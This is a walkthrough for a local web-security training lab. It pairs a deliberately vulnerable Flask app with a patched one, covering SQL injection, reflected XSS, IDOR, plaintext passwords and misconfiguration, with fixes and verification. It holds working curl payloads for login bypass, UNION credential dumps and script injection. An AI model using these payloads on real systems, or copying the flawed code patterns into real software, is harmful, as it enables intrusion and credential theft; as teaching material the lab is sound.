# 🧪 Secure Web App Lab: Walkthrough

> **Identify → Test → Fix → Verify**, using two local Flask apps:
>
> | App | File | URL |
> |-----|------|-----|
> | Vulnerable | [`vulnerable_app.py`](vulnerable_app.py) | `http://127.0.0.1:5000` |
> | Patched | [`patched_app.py`](patched_app.py) | `http://127.0.0.1:5001` |
>
> ⚠️ **Authorised, local use only.** Both apps bind to `127.0.0.1`, use an in-memory SQLite database with fake accounts, and lose all data on exit. Never run the payloads below against systems you don't own or lack written permission to test.
>
> All responses shown here were captured from real runs of these apps (Flask 3.1, Python 3.13). Session cookie values will differ on your machine.

---

## 0. Setup

```bash
cd 02-secure-web-app-lab
python3 -m venv venv
source venv/bin/activate            # Windows: venv\Scripts\activate
pip install -r requirements.txt
```

Use two terminals:

```bash
python vulnerable_app.py            # terminal 1 → :5000
```

```bash
python patched_app.py               # terminal 2 → :5001
```

**Test accounts** (fake): `alice / alice123`, `bob / bob123`, `admin / Adm1n!LabOnly`

**Shell variables used below:**

```bash
V=http://127.0.0.1:5000
P=http://127.0.0.1:5001
```

---

## Lab Map

| ID | Flaw | Where | OWASP 2021 | Section |
|----|------|-------|------------|---------|
| VULN-01 | SQL injection (auth bypass) | `POST /login` | A03 Injection | [§1](#1-vuln-01--sql-injection-in-login) |
| VULN-02 | SQL injection (UNION data theft) | `GET /search` | A03 Injection | [§2](#2-vuln-02--sql-injection-in-search) |
| VULN-03 | Reflected XSS | `GET /search` | A03 Injection (XSS) | [§3](#3-vuln-03--reflected-xss-in-search-feedback) |
| VULN-04 | IDOR / broken access control | `GET /api/profile/<id>` | A01 Broken Access Control | [§4](#4-vuln-04--idor-on-apiprofileuser_id) |
| VULN-05 | Plaintext passwords exposed | DB + API | A02 Cryptographic Failures | [§5](#5-vuln-05--plaintext-passwords) |
| VULN-06 | Insecure config (cookies, errors, headers, secret) | app-wide | A05 Security Misconfiguration | [§6](#6-vuln-06--security-misconfiguration) |

---

## 1. VULN-01: SQL Injection in Login

### Identify
`vulnerable_app.py` builds the login query with an f-string:

```python
sql = (
    "SELECT id, username, role FROM users "
    f"WHERE username = '{username}' AND password = '{password}'"
)
```

### Test: probe with a single quote

```bash
curl -s -X POST $V/login --data-urlencode "username=admin'" -d password=x
```

```text
Database error: unrecognized token: "x'"
Query: SELECT id, username, role FROM users WHERE username = 'admin'' AND password = 'x'
```

🔎 The quote broke the SQL syntax, which proves the input is parsed as code. The verbose error also prints the full query (VULN-06), so the attacker doesn't need to guess its structure.

### Test: authentication bypass

```bash
curl -s -i -c v.jar -X POST $V/login --data-urlencode "username=admin' -- " -d password=x
```

```text
HTTP/1.1 302 FOUND
Location: /
Set-Cookie: session=.eJyrVirKz0lVslJKTMnNzFPSUSotTi2Kz0xRsjKEsPMScxHStQBzLw-T...; Path=/
```

The database actually runs:

```sql
SELECT id, username, role FROM users WHERE username = 'admin' -- ' AND password = 'x'
--                                                           └── everything after -- is a comment
```

✅ **Result:** logged in as **admin** with no password. In a browser, enter `admin' -- ` (with a trailing space) as the username and anything as the password.

### Fix (`patched_app.py`)

```diff
-    sql = (
-        "SELECT id, username, role FROM users "
-        f"WHERE username = '{username}' AND password = '{password}'"
-    )
-    rows = run_query(sql)
+    rows = query(
+        "SELECT id, username, password_hash, role FROM users WHERE username = ?",
+        (username,),
+    )
+    stored_hash = rows[0]["password_hash"] if rows else _DUMMY_HASH
+    if rows and check_password_hash(stored_hash, password):
+        session.clear()          # regenerate the session on login
```

Why it works: with a `?` placeholder, the SQL text is compiled **before** any user data arrives. `admin' -- ` is compared as a literal string and matches no user.

### Verify

The patched app needs a CSRF token (see §6), so fetch the form first:

```bash
T=$(curl -s -c p.jar $P/ | grep -oP 'name="csrf_token" value="\K[^"]+' | head -1)
curl -s -i -b p.jar -c p.jar -X POST $P/login -d csrf_token=$T \
     --data-urlencode "username=admin' -- " -d password=x | grep -E 'HTTP/|class="err"'
```

```text
HTTP/1.1 401 UNAUTHORIZED
<p class="err">Invalid username or password.</p>
```

✅ Blocked, with a generic message that doesn't confirm whether `admin` exists.

---

## 2. VULN-02: SQL Injection in Search

### Identify

```python
sql = f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'"
```

### Test: UNION-based extraction
The products query returns **3 columns**, so a `UNION SELECT` with 3 columns from `users` gets appended to the results:

```bash
curl -s -G $V/search \
  --data-urlencode "q=zzz' UNION SELECT id, username, password FROM users-- " \
  | grep -E '<tr><td|result'
```

```html
<p>3 result(s)</p>
<tr><td>1</td><td>admin</td><td>Adm1n!LabOnly</td></tr>
<tr><td>2</td><td>alice</td><td>alice123</td></tr>
<tr><td>3</td><td>bob</td><td>bob123</td></tr>
```

✅ **Result:** every username and **plaintext password** dumped through a product search box. VULN-05 turns this from a hash leak into a full credential leak.

> Browser version: `http://127.0.0.1:5000/search?q=zzz' UNION SELECT id, username, password FROM users-- `

### Fix

```diff
-    sql = f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'"
-    rows = run_query(sql)
+    q = request.args.get("q", "")[:100]
+    rows = query(
+        "SELECT id, name, price FROM products WHERE name LIKE ? ESCAPE '\\'",
+        ("%" + q.replace("\\", "\\\\").replace("%", "\\%").replace("_", "\\_") + "%",),
+    )
```

The `%` wildcards are added to the **bound value**, not to the SQL. Escaping `%` and `_` stops users from injecting their own LIKE wildcards. The input is also capped at 100 characters.

### Verify

```bash
curl -s -G $P/search --data-urlencode "q=zzz' UNION SELECT id, username, password FROM users-- " | grep result
curl -s -G $P/search -d q=key | grep '<tr><td'
```

```html
<p>0 result(s)</p>
<tr><td>1</td><td>Security Key (FIDO2)</td><td>45.00</td></tr>
```

✅ The payload is treated as a product name (no match), and normal search still works.

---

## 3. VULN-03: Reflected XSS in Search Feedback

### Identify

```python
body = f"""
<p>You searched for: {q}</p>
...
"""
```

`q` is dropped straight into HTML with no output encoding.

### Test

```bash
curl -s -G $V/search --data-urlencode "q=<script>alert(document.cookie)</script>" | grep searched
```

```html
<p>You searched for: <script>alert(document.cookie)</script></p>
```

In a browser, open:

```
http://127.0.0.1:5000/search?q=<script>alert(document.cookie)</script>
```

✅ **Result:** an alert box shows `session=...`. The script runs in the app's origin, and because the cookie lacks `HttpOnly` (VULN-06), it can read the session token. A real attacker would send the victim a crafted link and exfiltrate the cookie with `fetch()` instead of `alert()`.

Other payloads to try (lab only): `<img src=x onerror=alert(1)>` · `<svg onload=alert(1)>`

### Fix

```diff
-    body = f"<p>You searched for: {q}</p> ..."
-    return page("Search results", body)
+    return render_template("search.html", title="Search results", q=q, rows=rows)
```

```jinja
{# search.html: the template name ends in .html, so Flask turns on Jinja2 auto-escaping #}
<p>You searched for: {{ q }}</p>
```

Defence in depth: a strict **Content-Security-Policy** (`script-src 'self'`) blocks inline scripts even if an escaping bug slips through later, and an **HttpOnly** cookie means a successful XSS still can't read the session.

### Verify

```bash
curl -s -G $P/search --data-urlencode "q=<script>alert(document.cookie)</script>" | grep searched
```

```html
<p>You searched for: &lt;script&gt;alert(document.cookie)&lt;/script&gt;</p>
```

✅ The payload is rendered as harmless text.

---

## 4. VULN-04: IDOR on `/api/profile/<user_id>`

### Identify

```python
@app.get("/api/profile/<int:user_id>")
def api_profile(user_id):
    if "user_id" not in session:          # authentication ✔
        return jsonify(error="login required"), 401
    rows = run_query(f"SELECT * FROM users WHERE id = {user_id}")   # authorisation ✘
    return jsonify(dict(rows[0]))
```

The endpoint checks *who you are* but never *whether you may see this record*.

### Test: log in as alice (id 2), then request someone else's id

```bash
curl -s -c a.jar -X POST $V/login -d username=alice -d password=alice123 -o /dev/null
curl -s -b a.jar $V/api/profile/2      # own profile
curl -s -b a.jar $V/api/profile/1      # admin's profile
```

```json
{"email":"alice@lab.local","id":2,"password":"alice123","private_note":"Payroll ref: LAB-PAY-2201","role":"user","username":"alice"}
{"email":"admin@lab.local","id":1,"password":"Adm1n!LabOnly","private_note":"Lab DB master key: LAB-KEY-0001","role":"admin","username":"admin"}
```

✅ **Result:** alice reads the admin's private note **and password**. In Burp, send the request to **Intruder** and iterate `user_id` over 1–100 to enumerate every account.

### Fix

```diff
 @app.get("/api/profile/<int:user_id>")
+@login_required
 def api_profile(user_id: int):
-    rows = run_query(f"SELECT * FROM users WHERE id = {user_id}")
+    if session["user_id"] != user_id and session.get("role") != "admin":
+        return jsonify(error="forbidden"), 403
+    rows = query(
+        "SELECT id, username, email, role, private_note FROM users WHERE id = ?",
+        (user_id,),
+    )
```

Authorisation is decided **server-side** from the signed session, never from the URL alone. The explicit column list also means credentials can't leak even to an authorised viewer.

### Verify

```bash
T=$(curl -s -c pa.jar $P/ | grep -oP 'name="csrf_token" value="\K[^"]+' | head -1)
curl -s -b pa.jar -c pa.jar -X POST $P/login -d csrf_token=$T -d username=alice -d password=alice123 -o /dev/null
curl -s -b pa.jar $P/api/profile/2
curl -s -i -b pa.jar $P/api/profile/1 | grep -E 'HTTP/|error'
curl -s $P/api/profile/1
```

```text
{"email":"alice@lab.local","id":2,"private_note":"Payroll ref: LAB-PAY-2201","role":"user","username":"alice"}
HTTP/1.1 403 FORBIDDEN
{"error":"forbidden"}
{"error":"login required"}
```

An admin can still read other profiles, which is the intended business rule:

```json
{"email":"bob@lab.local","id":3,"private_note":"MFA recovery code: 7741-LAB","role":"user","username":"bob"}
```

✅ Owner → 200, other user → **403**, anonymous → **401**, admin → 200.

---

## 5. VULN-05: Plaintext Passwords

| | Vulnerable | Patched |
|---|---|---|
| Storage | `password TEXT` → `alice123` | `password_hash` → `scrypt:32768:8:1$<salt>$<hash>` (Werkzeug) |
| Login check | `WHERE password = '...'` | `check_password_hash()` (constant-time compare) |
| API output | `SELECT *` (includes password) | explicit column list (no hash) |

```diff
-    (2, 'alice', 'alice123', ...)
+    generate_password_hash(pw)   # salted, memory-hard scrypt
```

✅ Verified above: patched profile JSON has no `password` field, and a SQLi dump (if one existed) would only yield salted hashes.

---

## 6. VULN-06: Security Misconfiguration

### Session cookie flags

```bash
curl -s -i -X POST $V/login -d username=alice -d password=alice123 | grep -i set-cookie
```

```text
Set-Cookie: session=.eJyrVirKz0lVslJKTMnNzFPSUSotTi2Kz0xRsjKEsPMScxHStQBzLw-T...; Path=/
```

```bash
# patched (after fetching a CSRF token as in §4)
Set-Cookie: session=.eJyrVoovSC3KTcxLzStRsiopKk3VUSrKz0lVslIqLU4tUtIBU_GZKUpWRhB2XmIuSDYxJzM5VakWANSkFdI...; Expires=...; HttpOnly; Path=/; SameSite=Lax
```

| Flag | Vulnerable | Patched | Effect |
|------|:---------:|:-------:|--------|
| `HttpOnly` | ❌ | ✅ | JavaScript (and XSS) can't read the cookie |
| `SameSite=Lax` | ❌ | ✅ | Cookie isn't sent on cross-site POSTs (CSRF) |
| `Secure` | ❌ | ⚙️ `LAB_COOKIE_SECURE=1` | HTTPS-only. Off by default because the lab runs over plain HTTP on localhost |
| Expiry | browser session | 30 min | Limits the window for stolen sessions |

> 💡 Flask session cookies are **signed, not encrypted**. Decoding the vulnerable admin cookie (Base64, plus zlib when the value starts with `.`) shows `{"role":"admin","user_id":1,"username":"admin"}`. With the hard-coded `SECRET_KEY="dev-secret-key"`, an attacker could **forge** an admin session (e.g. with `flask-unsign`). The patched app loads `FLASK_SECRET_KEY` from the environment, or generates a random 256-bit key at start-up.

### Security response headers

```bash
curl -s -I $V/ | sed -n '1,7p'
```

```text
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.13.18
Date: Mon, 30 Nov 2026 14:43:37 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 1093
Vary: Cookie
Connection: close
```

```bash
curl -s -I $P/ | grep -iE 'content-security|x-frame|x-content|referrer|strict'
```

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'; form-action 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: no-referrer
Strict-Transport-Security: max-age=31536000; includeSubDomains
```

### Verbose errors
The vulnerable app prints the raw SQL and database error (see §1). The patched app has generic `400/404/500` handlers (`"Something went wrong."`) and never echoes SQL.

### CSRF protection (bonus fix)
Every POST in the patched app needs a per-session `csrf_token`, checked with `secrets.compare_digest`:

```bash
curl -s -i -X POST $P/login -d username=alice -d password=alice123 | grep -E 'HTTP/|Bad request'
```

```text
HTTP/1.1 400 BAD REQUEST
<p>Bad request.</p><p><a href="/">Back</a></p>
```

Logout is also a CSRF-protected `POST` (it's a `GET` in the vulnerable app, so any `<img src=".../logout">` can log users out).

### Brute-force throttling (A07)

```bash
T=$(curl -s -c pc.jar $P/ | grep -oP 'name="csrf_token" value="\K[^"]+' | head -1)
for i in 1 2 3 4 5 6; do
  curl -s -o /dev/null -w "%{http_code} " -b pc.jar -c pc.jar -X POST $P/login \
       -d csrf_token=$T -d username=bob -d password=wrong$i
done; echo
```

```text
401 401 401 401 401 429
```

✅ After 5 failures in 5 minutes for the same IP + username, the patched app returns **429 Too Many Requests**.

---

## 7. Results Summary

| ID | Payload / test | Vulnerable (:5000) | Patched (:5001) |
|----|----------------|--------------------|-----------------|
| VULN-01 | `username=admin' -- ` | 302 → logged in as admin | 401 generic error |
| VULN-02 | `' UNION SELECT id, username, password FROM users-- ` | 3 credential rows | 0 results |
| VULN-03 | `<script>alert(document.cookie)</script>` | Script executes | `&lt;script&gt;` (text) |
| VULN-04 | alice → `/api/profile/1` | 200 + admin data | 403 forbidden |
| VULN-05 | Profile JSON | Contains `password` | No credential fields |
| VULN-06 | Cookie / headers / errors | No flags, no headers, SQL errors | HttpOnly + SameSite, CSP etc., generic errors |
| Extra | POST without CSRF token | n/a | 400 |
| Extra | 6 failed logins | Unlimited | 429 on 6th |

➡️ Formal write-up: [`../03-owasp-vulnerability-report/VULNERABILITY_ASSESSMENT_REPORT.md`](../03-owasp-vulnerability-report/VULNERABILITY_ASSESSMENT_REPORT.md)

## 8. Cleanup

```bash
# Ctrl+C in both terminals: the in-memory database is gone.
rm -f *.jar            # curl cookie jars (git-ignored anyway)
deactivate
```

<sub>Module 03 · Codomax Digital Solutions Cybersecurity & Ethical Hacking Virtual Internship · Local sandbox only.</sub>
